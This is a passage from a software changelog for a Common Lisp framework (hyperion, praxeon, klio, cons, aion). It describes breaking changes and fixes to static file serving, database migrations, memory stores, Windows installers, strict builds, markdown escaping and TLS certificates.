  could serve a file outside the root. An app or middleware that reads the body of a static
  response and expects a pathname (for example to log it, or to call `probe-file` on it) gets
  an `sb-sys:fd-stream` with element type `(unsigned-byte 8)` instead, and if it consumes the
  stream it must close it. `hyperion/router`, when it answers `HEAD` from a GET route, closes
  a file-stream body as it removes it. On `:uv`, a file-stream body is written in bounded pieces like a
  pathname body was, with `Content-Length` from the stream, and a `HEAD` response closes it
  after sending the length. On Clack backends, `hyperion:wrap-streaming-body` writes the stream
  in 64 KiB pieces (`hyperion::*file-piece-octets*`): Hunchentoot sends `Content-Length`, and
  Woo sends the file chunked, without `Content-Length`. An app on Woo that relied on a
  `Content-Length` for static files no longer gets one.

- **praxeon/memory-db: `ensure-schema` creates an index on `subject`, `<table>_subject_idx`**
  (#482). It builds it without `CONCURRENTLY`, so on a large existing table the first start
  after upgrading blocks writes to the table while the index builds. To avoid that, build it
  before deploying: `CREATE INDEX CONCURRENTLY IF NOT EXISTS <table>_subject_idx ON <table>
  (subject)`, outside a transaction; `ensure-schema` then finds it. An app that does not call
  `ensure-schema` and runs its own migrations adds that statement as a migration. Without the
  index, the exact second query that `recall-similar` makes when its first comes up short reads
  the whole table. pgvector 0.8 or later is recommended: on an older one there is no iterative
  scan, so that second query is made more often. See `docs/migrations.md` and
  `docs/dependencies.md`.

- **hyperion/session-db: make the DB session store over the app's mnemosyne pool, or pass
  `:backend`** (#636). `make-db-store` now takes a pool as well as a connection. A store made
  over one connection kept it for the life of the process, so after Postgres ended it (SQLSTATE
  57P01, at a provider's maintenance or a restart) every request carrying a session cookie
  failed with "Connection to database server lost" until the process restarted, while requests
  without one, and so a health check, kept working. Over a pool, each operation borrows a
  connection and, when Postgres has ended it, runs once more on a new connection opened from the
  pool's backend. Over one connection, `:backend` lets the store reconnect once and retry. An
  app that makes the store over one connection and passes neither still fails after a
  disconnect, as before.

- **praxeon/memory: `remember`, `observations-of`, `recall` and `recall-similar` take
  `:thread`, and an app's own memory store must accept it** (#317). A method of a store written
  outside this tree that does not accept `:thread` is refused when it is added, at load time.
  `:thread` NIL, the default, means facts about the subject, which is what every observation has
  been so far, so a call that does not pass it behaves as before, and a misspelt keyword is
  still an error. Such a store must also keep a superseding observation in its predecessor's
  thread in `supersede`, or an accepted correction of a thread observation becomes a fact about
  the subject, and must erase thread observations in `forget-subject`. `recall` refuses
  `:thread :all` for every store; `recall-similar` has no shared method, so a store's own
  `recall-similar` must refuse `:all` itself, as both stores in this tree do.
- **praxeon/memory: an app's own memory store implements `thread-progress` and
  `record-thread-progress` before `praxeon/observe` can use it** (#317). They keep an observer's
  progress on a thread (how many messages it has finished with, and the windows it gave up on),
  and `forget-subject` must reduce each of the subject's records to its mark, with no skipped
  windows, when it erases the subject's observations. `thread-progress` must return the skipped
  windows as they were recorded, including the `:closed` after a closed one, and in the order
  given: the observer reads whether a window is closed from that record alone, so a store that
  drops `:closed` makes it retry a window it closed. A store without both is refused when
  `make-observer` is called.
- **praxeon/memory-db: `supersede` refuses an observation that is already superseded**, as the
  in-memory store always has. It checks and writes under the store's lock in one transaction, and
  its UPDATE changes the row only while it is still current, so two supersessions of one
  observation, in one process or two, no longer leave two current replacements. An app that
  superseded the same observation twice now gets a `praxeon-error` on the second call. The
  embedding is computed before the lock is taken, so a read does not wait for the model.
- **praxeon/memory-db: every read needs three new columns, and `ensure-schema` adds them** (#317):
  `thread` (TEXT), `source_through` (BIGINT on Postgres, INTEGER on SQLite) and `condensed_from`
  (TEXT). `condensed_from` comes with the reflector (#464): it holds the ids a condensed
  observation replaced, and a table made before it needs it too, whether or not the app reflects.
  A read of the
  subject's facts filters on `thread IS NULL`, so on a table made before them every read fails,
  not only a thread's. An app acts if it does not call `ensure-schema` at start: it adds the three
  columns in its own migration before it reads. Existing rows become facts about their subject,
  as they were. `ensure-schema` also creates a second table, the observations table's name with
  `_progress` appended: `id` (TEXT, the primary key, which `record-thread-progress` upserts on),
  `subject` and `thread` (TEXT, not null), `observed` (BIGINT on Postgres, INTEGER on SQLite, not
  null), `skipped` (TEXT) and `updated_at` (BIGINT or INTEGER). An app with its own migrations
  creates it before using `praxeon/observe`; `forget-subject` works without it.
- **klio: a content file or directory whose name starts with `_` or `.` is no longer a page.**
  `klio:content-files`, and so `load-tree`, the watcher, listings and `export-site`, skip it,
  with everything under such a directory, so an author can keep a README or notes in the content
  directory (#557). A site acts if it publishes a page from a file named like `_about.md` or
  from a directory like `_posts/`: rename it, or its page and URL disappear. A plain
  `README.md` is still a page; name it `_README.md` to keep it out.

- **hyperion/desktop: `run-app` on `:uv` runs handlers on 2 worker threads and one event loop
  by default.**
  `run-app`'s `:workers` defaulted to NIL, so on `:uv` every handler ran on the loop thread, and
  a handler that waits (a model call, a slow query, a large file) held up every other request,
  including the page's polling and server-to-client streams. Hunchentoot hid this with a thread
  per connection. An app acts if it runs `run-app` with `:server :uv` (or `HYPERION_SERVER=uv`)
  and relies on inline dispatch: pass `:workers nil`. `run-app` also takes `:loops` now, which
  defaults to 1 on `:uv`: with workers, `:uv`'s own default is one loop per core, up to 4, on
  macOS and Linux, and one person's window does not need more than one. Pass `:loops nil` for
  that default. Other backends keep `start`'s defaults for both. (#472)
- **An image dumped by `scripts/dump-image.lisp` exits on an unhandled error, whatever command
  line dumped it.** `ouranos-dump:dump-executable` and `ouranos-dump:dump-core` now turn SBCL's
  debugger off in the image, so an unhandled error prints its message and a backtrace to
  standard error and exits with code 1. Images dumped by `bootstrap.lisp` and
  `scripts/build-desktop-app.lisp` already behaved this way, because they are dumped from
  processes started with `--script`, which turns the debugger off, and the core keeps that; an
  image dumped from an interactive session did not, and waited at the debugger's prompt, which on
  Windows is a desktop app that never exits and shows nothing. An app acts if its dumped image
  relies on SBCL's debugger, for a REPL of its own for example: pass `:debugger t` to
  `dump-executable` or `dump-core`, or call `sb-ext:enable-debugger` where it needs it. (#495)
- **A desktop app no longer loads libuv or mbedTLS from the source tree it was built from.**
  `aion/uv` and `aion/tls` searched `vendor/libuv` and `vendor/mbedtls` of the tree, found
  through ASDF at run time, after the copy beside the image. In a desktop bundle that tree is the
  build machine's, so a bundle missing its carried library still loaded on the machine or CI
  runner that built it, and failed only on a user's machine: the desktop-release check that
  removes the carried `libuv.dll` saw the app serving, on the runner's
  `vendor\libuv\lib\libuv.dll` (#472). `scripts/build-desktop-app.lisp` now sets
  `aion/platform:*search-source-tree*` to NIL in the app's image, and then the loaders try only
  `AION_UV_LIBRARY` or `AION_TLS_LIBRARY`, the copy beside the image, and the operating system's
  own search. Everything else, `bin/cons` and the tools dumped from the tree included, keeps
  searching the tree as before. An app acts if its bundle worked only on the build machine:
  carry the library, which `build-desktop-app.lisp` does for libuv and mbedTLS when the app loads
  them, or point `AION_UV_LIBRARY` or `AION_TLS_LIBRARY` at a copy.
  `scripts/verify-bundle-windows.ps1`'s control now compares long paths, and prints every copy
  of a removed DLL that was loaded. (#472)
- **`cons init --template web` scaffolds an app on `hyperion/server-uv` instead of
  `clack-handler-hunchentoot`.** The generated `.asd` depends on `hyperion/server-uv`, and the
  generated `start` passes `:workers 2` to `hyperion/server:start` when the server is `:uv`, so a
  slow handler does not hold up other requests. A project generated this way needs libuv: run
  `sbcl --script scripts/build-libuv.lisp` in the Ouranos tree. A libuv installed on the system
  is enough to run the project from source, but `cons bin` needs the one the tree built: it
  copies that libuv beside the `bin/<name>` it dumps, and stops with exit code 3 if the app
  would load a system copy (#513, below).
  Projects generated before this are unchanged. To keep Hunchentoot in a new project, replace
  `hyperion/server-uv` with `clack-handler-hunchentoot` in its `.asd`. (#472)
- **aion/pool: `pool-queued` is exact only when the pool is quiet** (#466). It is now
  `outstanding - running`, two counts read without a lock, so while jobs are being submitted and
  taken it is a reading of two changing numbers. An app that reads it to decide something while
  the pool is busy, rather than to report it, should not rely on it being exact. In the tree, only
  `aion/pool`'s own tests read it, and only once the pool is quiet.
- **A Windows update installs the whole new version or none of it.** Both installers,
  `scripts/installers/windows.nsi` and `windows.iss`, used to write the new files over the
  install directory one at a time, so an update that stopped part-way left a launcher and a
  `sbcl.core` from different versions, which the launcher refuses (exit 126). They now extract
  to `<install>.new`, have the staged `<name>.exe` check the staged core
  (`OURANOS_LAUNCHER_CHECK_ONLY=1`), and rename `<install>` to `<install>.old` and
  `<install>.new` to `<install>`. The launcher deletes `<install>.old` after it starts the
  runtime, and the next installer run finishes or undoes a swap that stopped between its
  renames. `hyperion/update`'s `launch-installer` starts the installer in its staging directory.
  An app acts if something it starts keeps the install directory as its current directory, or a
  file there open, after the app exits: the installer waits 20 seconds for the directory, then
  fails without changing anything and exits 2, the NSIS installer and the Inno one alike. An
  app acts too if its packaging puts its
  own files into the install directory after the installer runs, or keeps anything in
  `<install>.old` or `<install>.new`: both names are now the installers'. A bundle with
  `sbcl.core` and no `sbcl-runtime.exe`, or the other way round, is refused by
  `scripts/build-installer.ps1` and by both installers, which used to install it to fail at
  launch. An uninstaller that cannot be copied (Inno) or written (NSIS) into `<install>.new`
  stops the update before the swap, with exit 2. Both installers' exit codes are now: 0, the new
  version is installed and, on a silent run, the app was started; 2, the update failed and the
  installed version is unchanged (or, if the previous version could not be put back, the checked
  new copy is kept in `<install>.new` for the next run to finish); 3, the new version is
  installed but the app could not be started. An app or script that runs an installer itself
  and treats any non-zero code as "not updated" acts on 3. (#98)
- **`cons build`, `cons test` and `cons --strict` fail on an undefined variable in the project's
  own code.** SBCL reports an undefined variable when the compilation unit ends, after
  `compile-file` has returned without a failure. This includes a special variable that a later
  file of the same system defines with `defvar`. `cons/run:load-system-strictly` printed that
  WARNING and still loaded the system, so the target exited 0. It now fails the load with an
  error that names the system and each variable. A full WARNING that one of the project's own
  files signals when its fasl loads, such as a toplevel `warn`, fails the load the same way. Libraries outside the project directory are
  still loaded with their warnings muffled, including a library that signals a WARNING when its
  fasl loads. An app acts if its code has such a warning, which now fails its build. An app that
  carries its own strict-build script to catch this case can use `cons --strict build` instead.
  (#525)
- **hyperion/markdown: with `:allow-html nil`, an app's own 3bmd code-block renderer receives a
  fenced block's text unescaped, so it must escape `<`, `>` and `&` itself** (#559). `render`
  used to escape the whole source before 3bmd parsed it, so a renderer an app registered for
  `3bmd-code-blocks:*renderer*` was handed text that was already escaped. The safe mode now
  hands every renderer other than `:nohighlight` and `:colorize` the block's text as the author
  wrote it, as `:pygments` and `:chroma` expect, and prints that renderer's output unchanged. An
  app whose renderer writes its input into the page without escaping it now lets a fenced block
  put raw HTML on the page, so that renderer must escape its input. The fixed entry for #559
  below describes the rest of the change.

- **klio: HTML comments are removed from a page when it is loaded; `search.json` can be turned
  off, and a page can stay out of search** (#556). klio renders Markdown with raw HTML escaped,
  so an HTML comment (`<!-- ... -->`) in a page's body was shown on the page as visible text,
  and `/search.json` and the search index carried it too. An author who kept private notes in
  comments has been publishing them on any site exported or served this way. `load-document` now
  removes every comment from the body before rendering or indexing it, so `document-body`,
  `document-html`, `search-json` and `content-tree-index` no longer contain them. A comment is
  kept only when klio's renderer shows all of it, from `<!--` through `-->`, inside one `<code>`
  element on the page, as in one code span, one fenced block or one indented block. klio decides
  this by rendering a copy of the body, so a block quote, a `~~~` fence or a list item that
  renders as text does not keep a comment, and neither does a comment that starts in code and
  ends outside it. A body that contains one of the Unicode noncharacters U+FDD2 to U+FDD5 or
  U+FDE0 to U+FDEF has every comment removed. `<!-->` and `<!--->` are whole comments, as
  CommonMark 0.31.2 defines them, so the text after them is kept. A comment that is never closed
  removes the rest of the body, and the load warns. HTML comments are removed from the body
  only; use YAML `#` comments in front matter, where a `<!-- -->` in a value is kept and
  published. `klio:strip-html-comments` does the removal; its `:render` argument names the
  renderer, `render-markdown` by default. `make-site-options`, and so `site-app` and
  `export-site`, take `:search-path nil` to have no `search.json`: the export does not write it
  and the app does not serve it. A front-matter `search: false` leaves a page out of
  `search.json` and the search index; only `search: true` or no `search` key keeps it in.
  `search` is now a core key, read with `content-meta-search` or `(document-field d "search")`.
  An app acts if a theme or a script relied on comments in `document-body`, or read `search`
  with `(extra meta "search")`, which now returns NIL. An author who relied on comments being
  hidden should check what was already published.

- **praxeon: a `:tool-result` event can have the outcome `:started`, and `actor:*tool-call-id*`
  is bound while a means runs** (#532). A means that starts work which finishes after the call
  returns, such as an MCP task, returns `(actor:started-result text)`: the model is told `text`,
  and the call's `:tool-result` event has outcome `:started`, not `:ok`, because the call has
  not produced its result yet. The result comes later in an event of the means' own that
  carries the same `:id`; for MCP that is `:task-finished`. `actor:*tool-call-id*` is the
  model's id for the call while its means runs, and NIL otherwise. An app whose usage ledger
  or progress display branches on `:tool-result` outcomes meets `:started` from MCP tools on a
  connection made with `:tasks t`, and records the call's result from `:task-finished`, joined
  by `:id`. Nothing produces `:started` unless a means returns `started-result`.
- **Desktop: a macOS app from `scripts/build-dmg.sh` says it needs macOS 15.0, and
  `desktop-release.yml` builds it on `macos-15`** (#763). `LSMinimumSystemVersion` in the app's
  `Info.plist` was 11.0, which was never true: the bundle carries Homebrew's `sbcl` and
  `libzstd`, which need at least the macOS they were built on, so an app built on `macos-14`
  needed macOS 14. `scripts/verify-bundle-macos.sh` now fails a `.app` that has a binary needing
  a later macOS than its `LSMinimumSystemVersion` (check 0), and prints the OpenSSL the app
  loaded. An app that builds its own `.app` with `build-dmg.sh` on a newer macOS than 15 will
  fail that check until it builds on `macos-15` or older.

- **praxeon: the default Anthropic model is `claude-sonnet-5-5`** (#764), in place of
  `claude-sonnet-5`, which Anthropic now lists as a legacy model. `praxeon/llm:*default-model*`
  holds it. An app that sets neither `PRAXEON_ANTHROPIC_MODEL` nor `PRAXEON_LLM_MODEL` and makes
  an `anthropic` provider without `:model` now sends `claude-sonnet-5-5`, so its answers, token
  counts and price per token can change. To keep the old model, set
  `PRAXEON_ANTHROPIC_MODEL=claude-sonnet-5` or pass `:model "claude-sonnet-5"`.
  `claude-sonnet-5-5` allows 128,000 output tokens, so `*default-max-tokens*` (8,192) is
  unchanged. The documentation's examples now name
  `claude-opus-5-5` where they named `claude-opus-4-8`.
- **`aion/tests` runs its four sub-suites through ASDF, and a red aion run stops at the first
  failing one** (#992). `aion/tests` has no components now. It names `aion/csv/tests`,
  `aion/csv/types/tests`, `aion/clock/tests` and `aion/log/tests` in
  `:in-order-to ((test-op (test-op …)))`, and each of those signals an error from its
  `:perform` when a check fails, so `asdf:test-system` on any of them reports a failure through
  the exit code. A green run counts the same checks as before (623 on macOS arm64). **When a
  sub-suite fails, ASDF does not run the sub-suites after it**, so their reports are missing
  from that run; before, all four ran and the verdict came at the end. The function
  `aion/tests:run-tests` and the file `aion/tests/all.lisp` are gone: code that called
  `aion/tests:run-tests` calls `(asdf:test-system :aion/tests)` instead, as `aion/cons.lisp`'s
  `test` target now does.
- **cons: the strict load fails a call to a function that does not exist in the project's own
  code** (#1083). `cons build`, `cons test` and `cons --strict` load a project's own systems
  through `load-system-strictly`, which failed on a full compile `WARNING` and let every
  `STYLE-WARNING` through. SBCL reports a call to an undefined function as a `STYLE-WARNING`
  (`undefined function: PKG::NAME`), so such a call built and tested clean and failed only when
  it ran. It now fails the load, and the error names the function. **A project that loaded
  before can now fail:** define the function, or correct the name or package of the call. Other
  `STYLE-WARNING`s still do not fail, and an undefined function inside a library outside the
  project directory is still muffled. `cons/docs/user-guide.md` says the same.
- **`cons` refuses to run a build-spec target when the SBCL contribs on disk were compiled by
  a different SBCL version from the one that built `bin/cons`** (#701). After an SBCL install
  is replaced in place, `bin/cons` used to print its stale-image warning and continue, and a
  target then failed at its first `require` of a contrib it had not baked in, with
  `Don't know how to REQUIRE`, `System "sb-…" not found` or a fasl-version error. When
  `bin/cons` has a contrib directory, which in a dumped image means `SBCL_HOME` is set (the
  Windows installer sets it; on macOS and Linux it is usually not exported), `cons` now reads
  the version from the header of `sb-posix.fasl` there at startup. On a mismatch it prints both
  versions, the directory and the rebuild command
  (`sbcl --dynamic-space-size 4096 --script bootstrap.lisp`), then exits 1 before running the
  target. The built-in commands (`cons version`, `cons help`, `cons setup`, …) still run, and so
  does a target whose work runs in a subprocess `sbcl`, under the `sbcl` on `PATH`, whose
  contribs are its own: a Lisp target run with `--fresh` or marked `:isolate t`, and an `:sh`
  target. A `:steps` target is refused, with or without `--fresh`, when any of its steps does
  Lisp work, because cons performs the steps in its own image; the refusal names those steps
  (#1110). Any fatal toolchain finding now stops a target this way, including the existing
  "contribs cannot be loaded" one. When a contrib fails to load during a target for any
  other reason, `cons` prints where it loads contribs from before the error, or, with no
  `SBCL_HOME`, that it can load only the contribs `bootstrap.lisp` baked in. The stale-image
  warning no longer says that a dumped image carries its own contribs, and says whether it
  could check the contribs on disk. To act: rebuild `bin/cons` after every SBCL upgrade, and on
  macOS or Linux export `SBCL_HOME` if a project needs a contrib `bootstrap.lisp` does not
  bake in. New exports from `cons/toolchain`: `fasl-header-version`, `contrib-version-in`,
  `contrib-load-failure-p`, `contrib-failure-lines` and `explain-contrib-failure`; from
  `cons/run`, `toolchain-refusal`, which decides whether a target is refused.

### Fixed

- **`aion/tls:issue-certificate` writes every serial in DER's shortest form, so OpenSSL loads
  every certificate it issues** (#1519). About one certificate in 256 used to get a serial with a
  needless leading zero octet. mbedTLS read it, but OpenSSL 3 refused to load the certificate, so
  curl on Linux and macOS failed with "error adding trust anchors". A default serial is now 16
  random octets with the first between `#x40` and `#x7F`. A `:serial` the caller gives is read as
  an unsigned number: leading zero octets are dropped, a zero octet is added before a first octet
  whose top bit is set, and a zero serial or one over 20 octets signals. Before, the top bit of a
  given first octet was cleared, so `:serial #(#x80 1)` became `00 01`. It is now `00 80 01`,
  which is what `certificate-serial` returns for it.


- **Building an app with `scripts/build-desktop-app.lisp` no longer prints four undefined-function
  STYLE-WARNINGs from Ouranos files** (#1453). `scripts/fs.lisp` loads
  `aion/src/fs/delete-tree.lisp`, and `build-desktop-app.lisp` and `tree-natives.lisp` load
  `scripts/carry-natives.lisp`, as source, one form at a time, so a call above its definition
  warned: `aion/fs::%native` twice, and `ouranos-carry::%relink-files` and
  `ouranos-carry:open-carried-libraries`. `%native` now comes before the conditions that call it,
  and `carry-natives.lisp` declaims the other two. An app that filtered these warnings out of its
  build log can stop.

- **`dokimasia:run` starts the browser once more when the browser is killed by a signal before it
  is ready** (#1353). On a macOS runner, two browsers starting at the same moment were both killed
  by SIGKILL, and the run failed with none of its rows run. Any other failure to start, and a
  second failure of any kind, fails the run as before. When both starts fail, the reason in
  `report.txt` names both: "The browser was started twice. First: ... Second: ...". When the
  retry starts the browser, `report.txt` has the line "dokimasia: the browser's first start was
  killed by signal N (process P) before it was ready, so it was started again." and
  `report.json` has the same text in a new top-level field, `browser-retry`, which is `null`
  otherwise.

- **`praxeon/trace` span durations now come from the monotonic clock, so a clock adjustment no
  longer shortens a span or makes it end before it starts** (#1437). The tracer used to read the
  wall clock (`sb-ext:get-time-of-day`) at every event, so a span's start and end could come from
  readings on either side of a clock step or slew. It now reads the wall clock once, when a
  trace starts on a thread, and every timestamp in that trace is that reading plus the time
  elapsed on `get-internal-real-time`. `span-start` and `span-end` are still Unix nanoseconds
  and still line up with real time for a collector, to within whatever the clock was adjusted
  by during the trace. `span-duration-ns` is now monotonic time. On one WSL2 host the wall clock
  lost up to 5.3 ms against the monotonic clock in a 24 ms window, and a tool span came out
  shorter than the `praxeon.tool.duration_ms` measured inside it; the trace suite's check that
  `duration_ms` is no longer than its span failed in 21 of 300 runs there before this change and
  in none of 300 after it. An app needs no change.

- **A `--carry` or `--carry-license` path in a folder whose name has brackets is now carried,
  and so is a library whose own file name has them** (#1145). `carry-declared-libraries` in
  `scripts/carry-natives.lisp` gave each path from the command line to `probe-file`, which reads
  a string as a Lisp namestring, where `[ ] * ?` are wildcards and on Linux and macOS a
  backslash is an escape. A library in a folder named `lib [x]` stopped the desktop build with
  a file error about a wild pathname, instead of being carried. The paths are now read as the
  operating system's names for the files, with `uiop:parse-native-namestring`. The copy in the
  bundle, its license under `LICENSES/`, and the file `open-carried-libraries` opens when the app
  starts are named from the file's parts, so a library named `thing[1].dll` keeps that name,
  and so does its directory of notices, `LICENSES/thing[1]-licenses/`. `build-desktop-app.lisp`
  checks that each `--carry` and `--carry-license` file exists before it loads the app, and that
  check reads the paths the same way. On Windows a drive-relative `--carry C:sqlite3.dll` is now
  seen as the app's own SQLite, so the tree's copy is not carried beside it. A bundle that already
  built is not affected.

- **On Windows without `sha256sum` on `PATH`, `scripts/build-libuv.lisp`, `build-libgit2.lisp`,
  `build-mbedtls.lisp` and `build-sqlite.lisp` verify checksums again** (#1414). Their certutil
  fallback kept the carriage return at the end of certutil's hash line, so every download failed
  with `sha256 MISMATCH` while printing two identical values, and `scripts/setup.ps1` could not
  build libuv. A machine that added Git for Windows' `usr\bin` to `PATH` to get past this no
  longer needs to.

- **`hyperion/hyperion-view/build.ps1` builds the launcher when the checkout path contains a
  space** (#1414). It passed cl.exe `/Fo:"<dir>\"`, which Windows reads as an escaped quote, and
  the build failed with C1083, so `bootstrap.lisp` printed `launcher NOT built`. It now names the
  object file. A checkout that was moved, or built through a `subst` drive, to avoid the space can
  build from its own path.

- **`scripts/setup.ps1` installs SBCL from a PowerShell that is not running as administrator**
  (#1414). It ran the per-machine MSI with `msiexec /quiet`, which cannot show a UAC prompt, so
  from an ordinary shell the install failed with `msiexec exited 1603` and nothing was installed.
  Setup now checks whether the shell is elevated. An elevated shell keeps the silent install. Any
  other shell gets the UAC prompt and a progress bar (`/passive`), and a declined prompt stops
  setup with a message saying how to run it. With `-CI`, a shell that is not elevated stops with
  that message instead of prompting. Running SBCL's MSI by hand before setup is no longer needed.

- **On Windows without `sh` or `sha256sum` on `PATH`, `scripts/build-mbedtls.lisp` gets past
  its source-list check** (#1414). `scripts/mbedtls-sources.lisp` looked for a hash tool
  through `sh -c command -v` and had no certutil fallback, so it stopped with `No sha256 tool
  found` after the tarball's checksum had passed. On Windows it now looks tools up with
  `where` and falls back to certutil; elsewhere it still uses `sh -c command -v`.

- **praxeon/trace: the docs say what `praxeon.tool.duration_ms` measures** (#1383).
  `+tool-duration-ms+` says it is the `:ms` of the call's `:tool-result` event, which the actor
  measures with `get-internal-real-time` from just before the means' `act` until it has turned
  the result into a string. When the call's `:tool-call` and
  `:tool-result` are both recorded, it lies between 0 and the `execute_tool` span's length,
  because the span also covers the event and storage work around the call, on another clock. A
  `:tool-result` with no open call gets a span of length 0 that keeps the event's `:ms`, so
  there the value can exceed the span. The value is unchanged. An app that compared `duration_ms` with the span's length, or
  with a sleep inside the means, should expect it to be shorter, and on a Windows runner it
  recorded 5 ms for a means that sleeps 20 ms.

- **cons/coalton-repl: `cancel-evaluation` no longer ends the process when it arrives just as
  an evaluation starts or finishes** (#1411). The cancel interrupts the evaluation's thread,
  and SBCL can run that interrupt before the thread's own function starts. The interrupt used to
  signal `evaluation-stopped` unconditionally, and outside the evaluation's handler nothing
  caught it, so with the debugger disabled SBCL ended the whole process. Measured on macOS arm64:
  50 of 50 cancels sent the moment the evaluation's thread existed reached no handler, and so
  did a cancel in 2 of 100 short evaluations while a cancel was sent every millisecond. A cancel now signals only while the
  handler is in place, and a cancel that arrives earlier is acted on as soon as it is.
  `eval-input` then returns the `:error` result whose message says the evaluation was cancelled,
  and the session can evaluate again. The `:time-limit` stop works the same way. An app that
  called `cancel-evaluation` only after waiting for the evaluation to start, to avoid this, no
  longer needs to wait.

- **`scripts/setup.sh --check` fails when the installed SBCL is not the pinned version, on macOS
  too** (#1398). On macOS it printed `PASS` for any version, because SBCL comes from Homebrew
  there and Homebrew installs only its current version. Now a version other than
  `SBCL_VERSION` in `scripts/versions.env` is reported as `MISSING`, with how to build the
  pinned one with `scripts/build-sbcl.sh`; the one exception is arm64 Linux, where SBCL
  publishes no binary (#9). A developer whose Homebrew SBCL has moved past the pin sees the
  check fail until they build the pinned version. CI's macOS leg now builds the pinned SBCL
  from source instead of using Homebrew's.

- **`scripts/setup.ps1 -Check` fails when the installed SBCL is not the pinned version** (#1400).
  It printed `WARN` and passed, so Windows was the one OS where the doctor accepted any SBCL
  version. It now reports `MISSING`, with the fix: uninstall the other version and run
  `scripts/setup.ps1`, which installs `SBCL_VERSION` from `scripts/versions.env` but leaves an
  SBCL it finds alone.

- **On arm64 Linux, `scripts/setup.sh --check` no longer fails when SourceForge cannot be
  reached** (#1402). It decides whether SBCL publishes an arm64 binary at the pinned version by
  asking SourceForge, and only a 404 kept a different installed version as a `WARN`; no answer,
  or any other status, made it `MISSING`. Now no answer is a `WARN` on arm64, which says the
  server could not be asked, and setup keeps the installed SBCL instead of trying to download
  one. On x86-64 Linux, no answer or an unexpected status still makes a different version
  `MISSING`; a 404 there is still a `WARN`, as before.


- **hyperion/server: on Windows, `port-answering-p` and START's readiness probe return within
  their timeout** (#1265). Before this, a connect on Windows ran to the end whatever the timeout:
  `port-answering-p` took about 2.05 s for a free loopback port with its 0.5 s default, and about
  21 s for an address that drops packets. `start` asks this about its port unless it is given
  `:check-port nil`, and the port is usually free, so each start on Windows waited the 2.05 s.
  The connect now runs on its own thread, named `hyperion-connect`, and the socket is closed
  when the timeout passes. Linux and macOS are unchanged.
- **mnemosyne/conn: on SQLite, text with more than one statement no longer leaves the connection
  unable to close, and the error says why** (#1170). An app may rely on `exec`, `query` and
  `map-query` refusing text with more than one statement on both backends, as they already did:
  on Postgres the server refuses it (SQLSTATE 42601), because cl-postgres sends every statement
  through the extended protocol, with or without parameters and for DDL too. On SQLite, cl-sqlite
  refused it too, but left a prepared statement open, so closing the connection later failed with
  `SQLITE_BUSY`, and the error read `DB Error: NIL (Code: NIL)`. mnemosyne now refuses it before
  the driver, with `db-error` saying "SQL string contains more than one SQL statement", and leaves
  nothing open. What runs is the same on both backends: one statement, with or without a
  semicolon after it, followed by nothing but whitespace and SQL comments (`--` to the end of a
  line, `/* */`). Before, SQLite refused one statement followed by a newline or a comment. The test
  `a-string-with-two-statements-is-refused-and-neither-runs` pins both backends.

- **praxeon/llm: `endpoint-loopback-p` no longer reports a 6to4 or NAT64 address as this
  machine** (#1211). `http://[2002:7f00:1::]/` and `http://[64:ff9b::7f00:1]/` carry 127.0.0.1,
  but their traffic goes through a 6to4 relay or a NAT64 gateway and leaves the machine, and
  `endpoint-loopback-p` answered T for both. It now uses `aion/http-client:loopback-host-p`, the
  rule a request made with `:stay-local` is held to, so it answers NIL for 6to4 (`2002::/16`) and
  NAT64 (`64:ff9b::/96` and `64:ff9b:1::/48`) addresses, and for a dotted quad with a leading
  zero such as `0127.0.0.1`. `localhost`, 127.0.0.0/8, `::1` and `::ffff:127.0.0.1` are still
  true. An app that worked around this by checking for those prefixes itself can drop the check.

- **praxeon/web: `start` and `serve-forever` called without `:responder` run their turns**
  (#1339). Their default responder was `praxeon/actor:run-turn`, which the app calls with the
  locale as a third argument; `run-turn` read that as a keyword with no value, so every turn
  ended with "odd number of &KEY arguments". Both now default to the same responder as
  `make-app`. An app that passed its own `:responder` was not affected.

- **praxeon: with `:cache-messages t`, an app that replaces `agent-history` with another
  conversation has all of it sent again when it fits** (#1317, follow-up to #1321). The trim
  point was kept as an index into the history, so a replacement of the same length or longer
  still started from it, and the earliest exchanges were not sent although everything fitted. The
  trim point, `agent-trim-from` (now exported), is the first message sent after the last trim,
  compared by identity. A replaced history does not contain it, so the trim starts again. Two
  related changes:
  - A workflow's merge carries a child's trim point back to the agent when it is further on, so
    the next turn sends from about where the child's turn did. A child that trimmed into its own
    turn hands back the first message its `wf:parallel` group added instead, so the turns of
    children that merged before it are still sent.
  - The trim point is not moved back when the budget grows, for example after `move-conversation`
    to an agent with a larger `:history-budget`: less is sent than the budget allows until the
    history next outgrows it. Set `agent-trim-from` to NIL to send everything that fits at once,
    at the cost of one cache miss.

- **praxeon: a turn's wrap-up step keeps its tools, so it reads the cached tools and system
  prompt** (#1318). With `run-turn ... :on-step-limit :wrap-up`, the wrap-up request was sent no
  tools (`:tools nil`). A provider renders its prompt as tools, then system, then messages, so
  that request matched none of the cached prefix of the turn's earlier steps. Now, on a provider
  whose new `llm:honours-tool-choice-none-p` is true (Anthropic, and the OpenAI-compatible
  backends other than Meta's and Ollama), the wrap-up is sent the same tools as the earlier steps
  with `:tool-choice :none` (`tool_choice` none), and reads the cached tools and system prompt.
  The history is still sent at full price, because Anthropic drops cached message blocks when the
  tool choice changes. Any other provider is sent no tools, as before. That includes Ollama (the
  `"ollama"` backend, or any base URL on port 11434), which accepts `tool_choice` none and lets
  the model call a tool anyway. A wrap-up whose model returns a call anyway still signals
  `deliberation-failure` without running it.

- **`aion/cdp:browser-exited` says whether the browser was killed by a signal, and which one**
  (#1305). A browser killed by a signal while starting was reported as "exited with code 0"
  over the pipe transport, because libuv reports such a process with an exit status of 0, and
  with the signal's number as its code over the port transport. The new reader
  `browser-exited-signal` returns the signal's number, and `browser-exited-code` is now NIL for a
  browser that was killed. The report reads "was killed by signal N", and says when the browser
  wrote nothing to standard error.

- **A saved image with `aion/http-client` starts on a machine without the OpenSSL it was built
  against** (#1173). cl+ssl opens libssl and libcrypto when it loads, and SBCL reopens every shared
  object an image had open when it was saved, before the program runs, so such an image used to
  exit at startup, in `sb-sys:reopen-shared-objects`, even when it only made plain-http requests.
  Where cl+ssl is loaded (Linux and the other Unixes; not Windows, and not macOS since #905),
  `aion/http-client` now marks cl+ssl's two libraries so that SBCL does not reopen them, and
  reopens them itself at startup with `cl+ssl:reload`, inside a handler. Where OpenSSL is present
  an image behaves as before. Where it is missing, the image starts, plain-http requests work, and
  the first TLS use signals `aion/http-client:http-error` naming the library that could not be
  opened.

- **`hyperion/server-uv` no longer sends a chunked body to an HTTP/1.0 client** (#1244). A
  streamed response, one whose body is a function, was always sent with
  `Transfer-Encoding: chunked`, and HTTP/1.0 has no chunked transfer coding, so an HTTP/1.0
